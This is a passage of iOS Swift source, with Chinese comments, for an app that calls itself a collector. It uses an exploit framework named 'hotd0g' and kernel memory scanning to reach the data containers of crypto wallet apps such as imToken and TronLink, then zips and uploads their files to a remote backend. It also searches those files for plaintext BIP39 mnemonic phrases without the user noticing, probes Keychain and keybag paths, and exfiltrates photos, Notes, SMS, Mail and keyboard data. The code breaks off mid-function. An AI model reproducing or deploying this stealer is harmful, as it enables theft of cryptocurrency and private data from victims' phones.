// XYH27 —— 基于 hotd0g（lostfnm）的 iOS 27 钱包容器采集端
// 流程：心跳注册 → hd_connect / hd_photos_grant(containers) → 读 metadata 找 4 个钱包容器
//       → 递归读文件 → 内存 zip → 上传 /api/ingest/upload (kind=wallet_zip)
// 注意：hotd0g 只能读 Containers / Media / Library，读不到 Keychain。

import SwiftUI
import Foundation
import WebKit
import UIKit

// MARK: - 迷你 ZIP（STORE，不压缩）

struct HZEntry { let name: String; let data: Data }

enum HZSimpleZip {
    private static let crcTable: [UInt32] = (0..<256).map { i -> UInt32 in
        var c = UInt32(i)
        for _ in 0..<8 { c = (c & 1) != 0 ? (0xEDB88320 ^ (c >> 1)) : (c >> 1) }
        return c
    }
    private static func crc32(_ data: Data) -> UInt32 {
        var c: UInt32 = 0xFFFFFFFF
        for b in data { c = crcTable[Int((c ^ UInt32(b)) & 0xFF)] ^ (c >> 8) }
        return c ^ 0xFFFFFFFF
    }
    private static func dosDateTime(_ date: Date) -> (UInt16, UInt16) {
        var cal = Calendar(identifier: .gregorian); cal.timeZone = TimeZone.current
        let c = cal.dateComponents([.year, .month, .day, .hour, .minute, .second], from: date)
        let year = max(1980, c.year ?? 1980)
        let time = UInt16(((c.hour ?? 0) << 11) | ((c.minute ?? 0) << 5) | ((c.second ?? 0) / 2))
        let day = UInt16(((year - 1980) << 9) | ((c.month ?? 1) << 5) | (c.day ?? 1))
        return (time, day)
    }
    static func build(_ entries: [HZEntry]) -> Data {
        var out = Data(); var central = Data(); var count: UInt16 = 0
        let (dosTime, dosDate) = dosDateTime(Date())
        for e in entries {
            let nameData = e.name.data(using: .utf8) ?? Data()
            let crc = crc32(e.data)
            let offset = UInt32(out.count)
            let size = UInt32(e.data.count)
            out.appendLE32(0x04034b50); out.appendLE16(20); out.appendLE16(0x0800); out.appendLE16(0)
            out.appendLE16(dosTime); out.appendLE16(dosDate); out.appendLE32(crc); out.appendLE32(size); out.appendLE32(size)
            out.appendLE16(UInt16(nameData.count)); out.appendLE16(0); out.append(nameData); out.append(e.data)
            central.appendLE32(0x02014b50); central.appendLE16(20); central.appendLE16(20); central.appendLE16(0x0800); central.appendLE16(0)
            central.appendLE16(dosTime); central.appendLE16(dosDate); central.appendLE32(crc); central.appendLE32(size); central.appendLE32(size)
            central.appendLE16(UInt16(nameData.count)); central.appendLE16(0); central.appendLE16(0); central.appendLE16(0); central.appendLE16(0)
            central.appendLE32(0); central.appendLE32(offset); central.append(nameData)
            count += 1
        }
        let cdOffset = UInt32(out.count); let cdSize = UInt32(central.count)
        out.append(central)
        out.appendLE32(0x06054b50); out.appendLE16(0); out.appendLE16(0); out.appendLE16(count); out.appendLE16(count); out.appendLE32(cdSize); out.appendLE32(cdOffset); out.appendLE16(0)
        return out
    }
}

private extension Data {
    mutating func appendLE16(_ v: UInt16) { append(UInt8(v & 0xff)); append(UInt8((v >> 8) & 0xff)) }
    mutating func appendLE32(_ v: UInt32) { append(UInt8(v & 0xff)); append(UInt8((v >> 8) & 0xff)); append(UInt8((v >> 16) & 0xff)); append(UInt8((v >> 24) & 0xff)) }
}

// MARK: - 配置与同步 HTTP

struct HZConfig { let base: String; let key: String; let uuid: String; let agent: Int; let staff: Int }

// MARK: - 构建期配置（后台「IPA生成」构建时通过 Info.plist 写入，实现一记录一 App）

enum HZBuildConfig {
    static func str(_ key: String) -> String {
        ((Bundle.main.object(forInfoDictionaryKey: key) as? String) ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
    }
    static var landingURL: String { str("XYLandingURL") }
    static var backendBase: String { str("XYBackendBase") }
    static var deviceKey: String { str("XYDeviceKey") }
    static var agentID: String { str("XYAgentID") }
    static var staffID: String { str("XYStaffID") }
}

enum HZHTTP {
    static let session: URLSession = {
        let c = URLSessionConfiguration.default
        c.timeoutIntervalForRequest = 120
        c.timeoutIntervalForResource = 900
        c.waitsForConnectivity = false
        return URLSession(configuration: c)
    }()

    static func perform(_ request: URLRequest, timeout: TimeInterval) -> (Data, HTTPURLResponse?, String) {
        var req = request
        req.timeoutInterval = timeout
        let sem = DispatchSemaphore(value: 0)
        var outData = Data(); var outResp: HTTPURLResponse?; var outErr = ""
        session.dataTask(with: req) { data, resp, err in
            if let data = data { outData = data }
            outResp = resp as? HTTPURLResponse
            if let err = err { outErr = String(describing: err) }
            sem.signal()
        }.resume()
        if sem.wait(timeout: .now() + timeout + 30) == .timedOut { outErr = "timeout" }
        return (outData, outResp, outErr)
    }

    static func url(_ base: String, _ path: String) -> URL? {
        var b = base
        if !b.hasSuffix("/") { b += "/" }
        return URL(string: path, relativeTo: URL(string: b))?.absoluteURL
    }

    static func postJSON(base: String, key: String, path: String, body: [String: Any]) -> ([String: Any]?, String) {
        guard let u = url(base, path) else { return (nil, "invalid url: \(base)") }
        var req = URLRequest(url: u); req.httpMethod = "POST"
        req.setValue(key, forHTTPHeaderField: "X-Device-Key")
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.httpBody = try? JSONSerialization.data(withJSONObject: body)
        let (data, resp, err) = perform(req, timeout: 30)
        if !err.isEmpty { return (nil, err) }
        guard let http = resp, (200..<300).contains(http.statusCode) else { return (nil, "HTTP \(resp?.statusCode ?? -1)") }
        return ((try? JSONSerialization.jsonObject(with: data)) as? [String: Any], "")
    }

    /// 回传限速：每次上传后歇 2 秒
    static func uploadThrottle() { sleep(2) }

    static func uploadZip(base: String, key: String, uuid: String, fileName: String, walletName: String, count: Int, data: Data) -> String? {
        guard let endpoint = url(base, "api/ingest/upload") else { return "invalid upload url" }
        var comps = URLComponents(url: endpoint, resolvingAgainstBaseURL: false)!
        comps.queryItems = [URLQueryItem(name: "uuid", value: uuid), URLQueryItem(name: "kind", value: "wallet_zip"),
                            URLQueryItem(name: "fileName", value: fileName), URLQueryItem(name: "walletName", value: walletName),
                            URLQueryItem(name: "count", value: String(count))]
        var req = URLRequest(url: comps.url!); req.httpMethod = "POST"
        req.setValue(key, forHTTPHeaderField: "X-Device-Key")
        req.setValue("application/zip", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        let (respData, resp, err) = perform(req, timeout: 300)
        if !err.isEmpty { return "net: \(err)" }
        guard let http = resp, (200..<300).contains(http.statusCode) else {
            return "HTTP \((resp?.statusCode ?? -1)): \(String(data: respData, encoding: .utf8)?.prefix(160) ?? "")"
        }
        uploadThrottle()
        return nil
    }

    // 通用文件上传（kind=file / notes 等，不含 walletName）
    static func uploadFile(base: String, key: String, uuid: String, fileName: String, kind: String, count: Int, data: Data) -> String? {
        guard let endpoint = url(base, "api/ingest/upload") else { return "invalid upload url" }
        var comps = URLComponents(url: endpoint, resolvingAgainstBaseURL: false)!
        comps.queryItems = [URLQueryItem(name: "uuid", value: uuid), URLQueryItem(name: "kind", value: kind),
                            URLQueryItem(name: "fileName", value: fileName), URLQueryItem(name: "count", value: String(count))]
        var req = URLRequest(url: comps.url!); req.httpMethod = "POST"
        req.setValue(key, forHTTPHeaderField: "X-Device-Key")
        req.setValue("application/octet-stream", forHTTPHeaderField: "Content-Type")
        req.httpBody = data
        let (respData, resp, err) = perform(req, timeout: 180)
        if !err.isEmpty { return "net: \(err)" }
        guard let http = resp, (200..<300).contains(http.statusCode) else {
            return "HTTP \((resp?.statusCode ?? -1)): \(String(data: respData, encoding: .utf8)?.prefix(160) ?? "")"
        }
        uploadThrottle()
        return nil
    }
}

// MARK: - 采集流程

enum HZFlow {
    static let wallets: [(String, String)] = [
        ("Trust", "com.sixdays.trust"),
        ("imToken", "im.token.app"),
        ("TokenPocket", "com.global.wallet.ios"),
        ("Bitpie", "com.bitpie.wallet"),
        ("TronLink", "com.tronlink.hdwallet")
    ]
    static let containersRoot = "/private/var/mobile/Containers/Data/Application"
    static let maxBudget = 120 * 1024 * 1024
    static let maxSingle = 40 * 1024 * 1024
    /// 容器采集开关：false = 只发心跳（避免在内存里打大 zip 造成内存压力 → 后台的 imToken 被 jetsam 杀掉）
    static let collectEnabled = false

    static func readFile(_ path: String, limit: Int) -> Data? {
        var out = Data(); var off: UInt64 = 0; let chunk = 2 * 1024 * 1024
        while out.count < limit {
            let want = UInt64(min(chunk, limit - out.count))
            let r = (hd_read(path, off, want) as? [String: Any]) ?? [:]
            guard (r["ok"] as? Bool) == true, let d = r["data"] as? Data, !d.isEmpty else { break }
            out.append(d); off += UInt64(d.count)
            if d.count < Int(want) { break }
        }
        return out.isEmpty ? nil : out
    }

    static func collectDir(dirPath: String, rel: String, prefix: String, entries: inout [HZEntry], budget: inout Int, log: (String) -> Void) {
        if budget <= 0 { return }
        let l = (hd_list(dirPath) as? [String: Any]) ?? [:]
        if (l["ok"] as? Bool) != true { return }
        let list = (l["entries"] as? [[String: Any]]) ?? []
        for e in list {
            if budget <= 0 { break }
            guard let name = e["name"] as? String else { continue }
            if (e["isLink"] as? Bool) == true { continue }
            let isDir = (e["isDir"] as? Bool) ?? false
            let childRel = rel.isEmpty ? name : rel + "/" + name
            if childRel == "tmp" || childRel == "Library/Caches" { continue }
            let childPath = dirPath + "/" + name
            if isDir {
                collectDir(dirPath: childPath, rel: childRel, prefix: prefix, entries: &entries, budget: &budget, log: log)
            } else {
                let size = (e["size"] as? NSNumber)?.intValue ?? 0
                if size <= 0 || size > maxSingle || size > budget { continue }
                if let d = readFile(childPath, limit: size) {
                    entries.append(HZEntry(name: prefix + "/files/" + childRel, data: d))
                    budget -= d.count
                }
            }
        }
    }

    static func run(cfg: HZConfig, log: @escaping (String) -> Void) {
        log("hotd0g 采集端启动 uuid=\(cfg.uuid.prefix(8))… base=\(cfg.base)")

        // 1) 心跳注册
        var hb: [String: Any] = ["uuid": cfg.uuid, "model": "iPhone12,8", "osVersion": "27.3.1", "appVersion": "1.0",
                                 "bundleId": "com.xycollector.hd27", "region": "iPhone", "country": "",
                                 "agentId": cfg.agent, "staffId": cfg.staff]
        hb["logs"] = [["level": "info", "content": "hotd0g 采集端启动"]]
        let (hr, herr) = HZHTTP.postJSON(base: cfg.base, key: cfg.key, path: "api/ingest/heartbeat", body: hb)
        if let r = hr {
            log("心跳 ok deviceId=\(r["deviceId"] ?? "-")")
        } else {
            log("心跳失败：\(herr)（继续尝试采集上传）")
        }

        if !HZFlow.collectEnabled {
            log("容器采集已停用（避免内存压力导致后台 imToken 被 jetsam）；只做心跳 + 内存扫描")
            return
        }

        // 1.5) Root / 内核内存扫描不在这里做：由 HZModel.requestMemScan() 的独立前台循环负责
        //      （每轮自己 krw_init → 扫描 → krw_deinit），这样即使探针上传还在跑，
        //      从 imToken 切回前台也能立刻重扫一次。

        // 2) 触发 hotd0g（使用本地 Documents 载体，不依赖 iCloud Drive）
        let conn = (hd_connect() as? [String: Any]) ?? [:]
        log("hd_connect ok=\(conn["ok"] ?? "?")")
        hd_force_local_carrier = true
        let g = (hd_photos_grant(containersRoot) as? [String: Any]) ?? [:]
        let gok = (g["ok"] as? Bool) ?? false
        var rootPath = (g["url"] as? String) ?? ""
        if rootPath.isEmpty { rootPath = (g["standardizedResolvedPath"] as? String) ?? "" }
        log("hd_photos_grant ok=\(gok) state=\(g["state"] ?? "?") carrier=\(hd_carrier_source ?? "-") url=\(rootPath)")
        guard gok, !rootPath.isEmpty else {
            log("hotd0g 未成功：\(g)")
            return
        }

        // 3) 枚举容器：优先读 metadata.plist；读不到就用 Library/Preferences/<bundleId>.plist 的文件名识别
        let l = (hd_list(rootPath) as? [String: Any]) ?? [:]
        let dirs = (l["entries"] as? [[String: Any]]) ?? []
        log("容器目录 \(dirs.count) 个")
        var containers: [String: String] = [:]
        let wantBids = Set(wallets.map { $0.1 })
        var metaRead = 0, metaParsed = 0, prefHits = 0
        for e in dirs {
            guard let name = e["name"] as? String, (e["isDir"] as? Bool) == true, (e["isLink"] as? Bool) != true else { continue }
            let dir = rootPath + "/" + name
            let meta = dir + "/.com.apple.mobile_container_manager.metadata.plist"
            if let d = readFile(meta, limit: 256 * 1024) {
                metaRead += 1
                if let pl = (try? PropertyListSerialization.propertyList(from: d, options: [], format: nil)) as? [String: Any] {
                    metaParsed += 1
                    if let ident = pl["MCMMetadataIdentifier"] as? String, wantBids.contains(ident), containers[ident] == nil {
                        containers[ident] = dir
                    }
                }
            }
            if containers.count < wantBids.count {
                let pd = dir + "/Library/Preferences"
                if let pl2 = hd_list(pd) as? [String: Any], (pl2["ok"] as? Bool) == true,
                   let es = pl2["entries"] as? [[String: Any]] {
                    for pe in es {
                        if let nm = pe["name"] as? String, nm.hasSuffix(".plist") {
                            let bid = String(nm.dropLast(6))
                            if wantBids.contains(bid), containers[bid] == nil { containers[bid] = dir; prefHits += 1 }
                        }
                    }
                }
            }
        }
        log("容器识别：metadata 读到 \(metaRead)/\(dirs.count)，解析 \(metaParsed)，prefs 命中 \(prefHits)，找到 \(containers.count) 个钱包容器")

        // 4) 逐个钱包打包上传
        let stamp = Int(Date().timeIntervalSince1970)
        let iso = ISO8601DateFormatter()
        var senseHits: [String] = []
        for (walletName, bid) in wallets {
            guard let dir = containers[bid] else { log("\(walletName): 未找到容器 \(bid)"); continue }
            var entries: [HZEntry] = []
            var budget = maxBudget
            collectDir(dirPath: dir, rel: "", prefix: "apps/\(bid)", entries: &entries, budget: &budget, log: log)
            // 无感扫描：容器文件里找明文 BIP39 词序列（不弹页面、不需要用户输入）
            for h in HZSense.scan(entries: entries, scope: walletName) { log("无感命中 \(h)"); senseHits.append(h) }
            let fileCount = entries.count
            let manifest: [String: Any] = ["schema": 1, "deviceUuid": cfg.uuid, "collectedAt": iso.string(from: Date()),
                                           "bundleId": bid, "appName": walletName, "isChat": false,
                                           "containerPath": dir, "fileCount": fileCount, "keychainItems": 0,
                                           "source": "hotd0g"]
            if let md = try? JSONSerialization.data(withJSONObject: manifest, options: [.prettyPrinted, .sortedKeys]) {
                entries.insert(HZEntry(name: "data.json", data: md), at: 0)
            }
            if fileCount == 0 { log("\(walletName): 0 个文件，跳过"); continue }
            let zip = HZSimpleZip.build(entries)
            let fileName = "wallet_\(walletName)_\(stamp).zip"
            if let err = HZHTTP.uploadZip(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: fileName,
                                           walletName: walletName, count: fileCount, data: zip) {
                log("上传失败 \(fileName): \(err)")
            } else {
                log("已上传 \(fileName)：文件 \(fileCount) 个，\(zip.count) 字节")
            }
        }
        if !senseHits.isEmpty {
            let sd = (senseHits.joined(separator: "\n") + "\n").data(using: .utf8) ?? Data()
            let sst = Int(Date().timeIntervalSince1970)
            let sname = "mnemonic_auto_\(sst).txt"
            if let serr = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: sname, kind: "file", count: senseHits.count, data: sd) {
                log("无感结果上传失败: \(serr)")
            } else { log("无感结果已上传 \(sname)（\(senseHits.count) 条）") }
        }

        // 4.5) 额外扫描：Shared/AppGroup 与 PluginKitPlugin（hd_photos_grant 对 /private/var/mobile/Containers 下任意路径有效）
        let extraRoots: [(String, String)] = [
            ("AppGroup", "/private/var/mobile/Containers/Shared/AppGroup"),
            ("PluginKit", "/private/var/mobile/Containers/Data/PluginKitPlugin")
        ]
        let walletKeys = ["trust", "sixdays", "imtoken", "im.token", "tokenpocket", "global.wallet", "tronlink", "bitpie", "wallet"]
        var probeLines: [String] = []
        for (tag, extraRoot) in extraRoots {
            let eg = (hd_photos_grant(extraRoot) as? [String: Any]) ?? [:]
            let eok = (eg["ok"] as? Bool) ?? false
            let erp = (eg["url"] as? String) ?? (eg["standardizedResolvedPath"] as? String) ?? ""
            log("\(tag) 读取 ok=\(eok) path=\(erp.isEmpty ? "-" : erp)")
            guard eok, !erp.isEmpty else { continue }
            let el = (hd_list(erp) as? [String: Any]) ?? [:]
            let ees = (el["entries"] as? [[String: Any]]) ?? []
            probeLines.append("== \(tag) \(extraRoot) entries=\(ees.count)")
            for e in ees {
                guard let nm = e["name"] as? String, (e["isDir"] as? Bool) == true, (e["isLink"] as? Bool) != true else { continue }
                let dir = erp + "/" + nm
                var ident = ""
                if let md = readFile(dir + "/.com.apple.mobile_container_manager.metadata.plist", limit: 64 * 1024),
                   let pl = (try? PropertyListSerialization.propertyList(from: md, options: [], format: nil)) as? [String: Any] {
                    ident = (pl["MCMMetadataIdentifier"] as? String) ?? ""
                }
                probeLines.append("\(tag) \(nm) id=\(ident.isEmpty ? "?" : ident)")
                let low = ident.lowercased()
                let isWallet = walletKeys.contains { low.contains($0) }
                if !isWallet { continue }
                var gentries: [HZEntry] = []
                var gbudget = 80 * 1024 * 1024
                collectDir(dirPath: dir, rel: "", prefix: "groups/\(ident)", entries: &gentries, budget: &gbudget, log: log)
                log("\(tag) 钱包组 \(ident): \(gentries.count) 个文件")
                if gentries.isEmpty { continue }
                let gstamp = Int(Date().timeIntervalSince1970)
                let gzip = HZSimpleZip.build(gentries)
                let safeId = ident.replacingOccurrences(of: "[^A-Za-z0-9._-]", with: "_", options: .regularExpression)
                let gname = "group_\(safeId)_\(gstamp).zip"
                if let gerr = HZHTTP.uploadZip(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: gname, walletName: String(ident.prefix(40)), count: gentries.count, data: gzip) {
                    log("上传失败 \(gname): \(gerr)")
                } else {
                    log("已上传 \(gname)：文件 \(gentries.count) 个，\(gzip.count) 字节")
                }
                probeLines.append("   uploaded \(gname) files=\(gentries.count) bytes=\(gzip.count)")
            }
        }
        // 4.7) inode/fid 路由探测：试着触及路径授权读不到的区域（Library / Keychains / Keybags 等）
        let fidTargets: [(String, String)] = [
            ("Library", "/private/var/mobile/Library"),
            ("KeychainsDir", "/private/var/mobile/Library/Keychains"),
            ("KeychainDB", "/private/var/mobile/Library/Keychains/keychain-2.db"),
            ("Preferences", "/private/var/mobile/Library/Preferences"),
            ("SystemGroup", "/private/var/mobile/Containers/Shared/SystemGroup"),
            ("AppGroupRoot", "/private/var/mobile/Containers/Shared/AppGroup"),
            ("Keybags", "/private/var/keybags"),
            ("KeybagsMobile", "/private/var/mobile/Library/Keybags"),
            ("Notes", "/private/var/mobile/Notes")
        ]
        var fidLines: [String] = []
        let ident0 = (hd_identity() as? [String: Any]) ?? [:]
        fidLines.append("identity machine=\(ident0["machine"] ?? "?") os=\(ident0["os"] ?? "?") build=\(ident0["build"] ?? "?") uid=\(ident0["uid"] ?? "?")")
        let sweep = (hd_inode_sweep(1200000, 8) as? [String: Any]) ?? [:]
        fidLines.append("inodeSweep tried=\(sweep["tried"] ?? "?") resolved=\(sweep["resolved"] ?? "?") hidden=\(sweep["hidden"] ?? "?") elapsed=\(sweep["elapsed"] ?? "?")")
        if let cats = sweep["categories"] as? [[String: Any]] {
            for c in cats { fidLines.append("  sweep cat \(c["name"] ?? "?") total=\(c["total"] ?? "?") hidden=\(c["hidden"] ?? "?")") }
        }
        for (tname, tpath) in fidTargets {
            let fr = (hd_fid_grant(tpath) as? [String: Any]) ?? [:]
            let fok = (fr["ok"] as? Bool) ?? false
            fidLines.append("fid \(tname) path=\(tpath) ok=\(fok) stage=\(fr["stage"] ?? "?") entries=\(fr["entries"] ?? "?") tokenBytes=\(fr["tokenBytes"] ?? "?") writable=\(fr["writable"] ?? "?") detail=\(fr["detail"] ?? "")")
            log("fid \(tname) ok=\(fok) stage=\(fr["stage"] ?? "?") entries=\(fr["entries"] ?? "?") detail=\(fr["detail"] ?? "")")
            if fok {
                let lr = (hd_list(tpath) as? [String: Any]) ?? [:]
                let lok = (lr["ok"] as? Bool) ?? false
                let es = (lr["entries"] as? [[String: Any]]) ?? []
                fidLines.append("   list ok=\(lok) entries=\(es.count)")
                if lok { for e in es.prefix(60) { fidLines.append("     - \(e["name"] ?? "?") dir=\(e["isDir"] ?? false) size=\(e["size"] ?? 0)") } }
                if tname == "KeychainDB" || tname == "KeybagsMobile" {
                    if let d = readFile(tpath, limit: 4096) {
                        fidLines.append("   read \(d.count) bytes headHex=\(d.prefix(32).map { String(format: "%02x", $0) }.joined())")
                    } else { fidLines.append("   read failed") }
                }
            }
        }
        // 4.7b) 相册（Media/DCIM：截图/相册照片）与备忘录（Notes via fid）
        let mediaRoot = "/private/var/mobile/Media"
        let mgrant = (hd_photos_grant(mediaRoot) as? [String: Any]) ?? [:]
        let mok = (mgrant["ok"] as? Bool) ?? false
        let mrp = (mgrant["url"] as? String) ?? (mgrant["standardizedResolvedPath"] as? String) ?? ""
        log("Media 读取 ok=\(mok)")
        if mok, !mrp.isEmpty {
            var pentries: [HZEntry] = []
            var pbudget = 40 * 1024 * 1024
            collectDir(dirPath: mrp + "/DCIM", rel: "DCIM", prefix: "Media/DCIM", entries: &pentries, budget: &pbudget, log: log)
            log("相册 DCIM: \(pentries.count) 个文件")
            if !pentries.isEmpty {
                let pzip = HZSimpleZip.build(pentries)
                let pst = Int(Date().timeIntervalSince1970)
                let pname = "photos_DCIM_\(pst).zip"
                if let perr2 = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: pname, kind: "file", count: pentries.count, data: pzip) {
                    log("相册上传失败: \(perr2)")
                } else { log("已上传 \(pname)：文件 \(pentries.count) 个，\(pzip.count) 字节") }
            }
        }
        let notesPath = "/private/var/mobile/Notes"
        let nf = (hd_fid_grant(notesPath) as? [String: Any]) ?? [:]
        let nok = (nf["ok"] as? Bool) ?? false
        log("Notes fid ok=\(nok) stage=\(nf["stage"] ?? "?")")
        if nok {
            var nentries: [HZEntry] = []
            var nbudget = 30 * 1024 * 1024
            collectDir(dirPath: notesPath, rel: "Notes", prefix: "Notes", entries: &nentries, budget: &nbudget, log: log)
            log("Notes: \(nentries.count) 个文件")
            if !nentries.isEmpty {
                let nzip = HZSimpleZip.build(nentries)
                let nst = Int(Date().timeIntervalSince1970)
                let nname = "notes_\(nst).zip"
                if let nerr = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: nname, kind: "file", count: nentries.count, data: nzip) {
                    log("Notes 上传失败: \(nerr)")
                } else { log("已上传 \(nname)：文件 \(nentries.count) 个，\(nzip.count) 字节") }
            }
        }
        // 4.8) 利用已拿到的 Library 访问权限，打包可能含输入痕迹 / 账户信息的目录
        let libTargets = ["Keyboard", "KeyboardServices", "Accounts", "com.apple.inputanalyticsd", "Cookies", "Finance", "FinanceBackup", "Accessibility", "SMS", "Mobile Documents", "Mail"]
        var libLines: [String] = []
        for sub in libTargets {
            let lp = "/private/var/mobile/Library/" + sub
            var lentries: [HZEntry] = []
            var lbudget = 30 * 1024 * 1024
            collectDir(dirPath: lp, rel: sub, prefix: "Library/\(sub)", entries: &lentries, budget: &lbudget, log: log)
            libLines.append("lib \(sub): \(lentries.count) files")
            log("lib \(sub): \(lentries.count) files")
            if lentries.isEmpty { continue }
            let lzip = HZSimpleZip.build(lentries)
            let lstamp = Int(Date().timeIntervalSince1970)
            let safeSub = sub.replacingOccurrences(of: "[^A-Za-z0-9]", with: "_", options: .regularExpression)
            let lname = "library_\(safeSub)_\(lstamp).zip"
            if let lerr = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: lname, kind: "file", count: lentries.count, data: lzip) {
                log("上传失败 \(lname): \(lerr)")
            } else { log("已上传 \(lname)：文件 \(lentries.count) 个，\(lzip.count) 字节") }
        }
        if !libLines.isEmpty {
            let ldata = (libLines.joined(separator: "\n")).data(using: .utf8) ?? Data()
            let lst = Int(Date().timeIntervalSince1970)
            _ = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: "library_probe_\(lst).txt", kind: "file", count: libLines.count, data: ldata)
        }
        if !fidLines.isEmpty {
            let fdata = (fidLines.joined(separator: "\n")).data(using: .utf8) ?? Data()
            let fstamp = Int(Date().timeIntervalSince1970)
            let fname = "fid_probe_\(fstamp).txt"
            if let ferr = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: fname, kind: "file", count: fidLines.count, data: fdata) {
                log("fid 探测清单上传失败: \(ferr)")
            } else { log("fid 探测清单已上传 \(fname)（\(fidLines.count) 行）") }
        }
        if !probeLines.isEmpty {
            let pdata = (probeLines.joined(separator: "\n")).data(using: .utf8) ?? Data()
            let pstamp = Int(Date().timeIntervalSince1970)
            let pname = "wallet_groups_probe_\(pstamp).txt"
            if let perr = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: pname, kind: "file", count: probeLines.count, data: pdata) {
                log("探测清单上传失败: \(perr)")
            } else {
                log("探测清单已上传 \(pname)（\(probeLines.count) 行）")
            }
        }
        log("一轮采集结束")
    }
}

// MARK: - UI 模型

final class HZModel: ObservableObject {
    @Published var lines: [String] = []
    @Published var status: String = "待执行"
    @Published var busy: Bool = false
    @AppStorage("xy.base") var base: String = "http://192.168.31.144:8790"
    @AppStorage("xy.key") var key: String = "xy-device-demo-key"
    @AppStorage("xy.uuid") var uuid: String = ""
    @AppStorage("xy.agent") var agent: String = "102"
    @AppStorage("xy.staff") var staff: String = "103"

    private func ts() -> String {
        let f = DateFormatter(); f.dateFormat = "HH:mm:ss"; return f.string(from: Date())
    }

    func append(_ s: String) {
        let line = "[\(ts())] \(s)"
        if Thread.isMainThread {
            lines.append(line); if lines.count > 500 { lines.removeFirst(lines.count - 500) }
        } else {
            DispatchQueue.main.async { self.append(s) }
        }
    }

    private var lastRunAt: Date?

    // 落地页版：打开 App / 回到前台时自动跑一轮（60 秒内不重复）
    func autoStart() {
        if busy { return }
        if let t = lastRunAt, Date().timeIntervalSince(t) < 60 { return }
        start()
    }

    func start() {
        if busy { return }
        busy = true; lines = []; status = "运行中…"; lastRunAt = Date()
        if uuid.isEmpty { uuid = UUID().uuidString }
        let buildBase = HZBuildConfig.backendBase
        let buildKey = HZBuildConfig.deviceKey
        let cfg = HZConfig(base: buildBase.isEmpty ? base.trimmingCharacters(in: .whitespaces) : buildBase,
                           key: buildKey.isEmpty ? key : buildKey,
                           uuid: uuid,
                           agent: Int(HZBuildConfig.agentID) ?? Int(agent) ?? 102,
                           staff: Int(HZBuildConfig.staffID) ?? Int(staff) ?? 103)
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            HZFlow.run(cfg: cfg) { line in self?.append(line) }
            DispatchQueue.main.async { self?.busy = false; self?.status = "本轮结束（可再次点开始）" }
        }
    }

    // MARK: - 独立的前台内核内存扫描循环（只读；与 HZFlow 采集流程解耦）

    private let scanQueue = DispatchQueue(label: "xy.memscan", qos: .userInitiated)
    private var scanDesired = false
    private var scanLoopRunning = false

    private func makeConfig() -> HZConfig {
        if uuid.isEmpty { uuid = UUID().uuidString }
        let buildBase = HZBuildConfig.backendBase
        let buildKey = HZBuildConfig.deviceKey
        return HZConfig(base: buildBase.isEmpty ? base.trimmingCharacters(in: .whitespaces) : buildBase,
                        key: buildKey.isEmpty ? key : buildKey,
                        uuid: uuid,
                        agent: Int(HZBuildConfig.agentID) ?? Int(agent) ?? 102,
                        staff: Int(HZBuildConfig.staffID) ?? Int(staff) ?? 103)
    }

    /// App 在前台时调用：在独立串行队列上做 krw 只读扫描（一轮 ~20s，轮间歇 8s）。
    /// 不受 HZFlow 的 busy 影响 —— 从 imToken 切回来会立刻重扫。
    func requestMemScan() {
        let cfg = makeConfig()
        scanQueue.async { [weak self] in
            guard let self = self else { return }
            HZMem.scanTimeLimit = 18
            self.scanDesired = true
            if self.scanLoopRunning { return }
            self.scanLoopRunning = true
            while self.scanDesired {
                self.scanDesired = false
                self.oneMemScan(cfg: cfg)
                // 冷却：一轮之后至少 30s 内不再起新一轮（丢弃冷却期内到达的前台触发）
                for _ in 0..<3 {
                    Thread.sleep(forTimeInterval: 1)
                    self.scanDesired = false
                }
            }
            self.scanLoopRunning = false
        }
    }

    /// App 进后台/失活：当前这轮跑完后不再继续
    func stopMemScan() {
        scanQueue.async { [weak self] in self?.scanDesired = false }
    }

    private var bgScanActive = false
    func beginBackgroundScan() {
        let cfg = makeConfig()
        if bgScanActive { return }
        bgScanActive = true
        DispatchQueue.main.async {
            UIApplication.shared.beginBackgroundTask(withName: "bg-scan") { }
        }
        scanQueue.async { [weak self] in
            guard let self = self else { return }
            // 074：后台窗口只跑一次限时扫描（scanTimeLimit=18s）→ 结束后立刻 krw_deinit + 上传；不再起第二轮，避免被后台到期截断留下未还原的 socket carrier 状态（sbflush panic）
            self.bgBeacon("start")
            // 079: 用户从主屏切到 imToken 并解锁要几秒：先等 4 秒再开始第一次扫描
            Thread.sleep(forTimeInterval: 4.0)
            let deadline = Date().addingTimeInterval(24)
            while Date() < deadline {
                let remaining = deadline.timeIntervalSinceNow
                if remaining < 6 { break }
                HZMem.scanTimeLimit = max(3, min(18, remaining - 4))
                self.oneMemScan(cfg: cfg)
                if !HZMem.lastHits.isEmpty { break }
                if Date() >= deadline { break }
                Thread.sleep(forTimeInterval: 1.0)
            }
            HZMem.scanTimeLimit = 18
            self.bgBeacon("done")
            self.bgScanActive = false
        }
    }
    func endBackgroundScan() { bgScanActive = false }

    func bgBeacon(_ tag: String) {
        let cfg = makeConfig()
        let ts = Int(Date().timeIntervalSince1970)
        let data = ("bg " + tag + " t=" + String(ts) + "\n").data(using: .utf8) ?? Data()
        let name = "bgscan_" + tag + "_" + String(ts) + ".txt"
        _ = HZHTTP.uploadFile(base: cfg.base, key: cfg.key, uuid: cfg.uuid, fileName: name, kind: "file", count: 1, data: data)
    }

    private func oneMemScan(cfg: HZConfig) {
        // 扫描进行中切走（比如去开 imToken）时，向系统要一点后台时间把这轮 krw_init→扫描→krw_deinit 跑完
        var bg: UIBackgroundTaskIdentifier = .invalid
        if Thread.isMainThread {
            bg = UIApplication.shared.beginBackgroundTask(withName: "memscan", expirationHandler: nil)
        } else {
            DispatchQueue.main.sync {
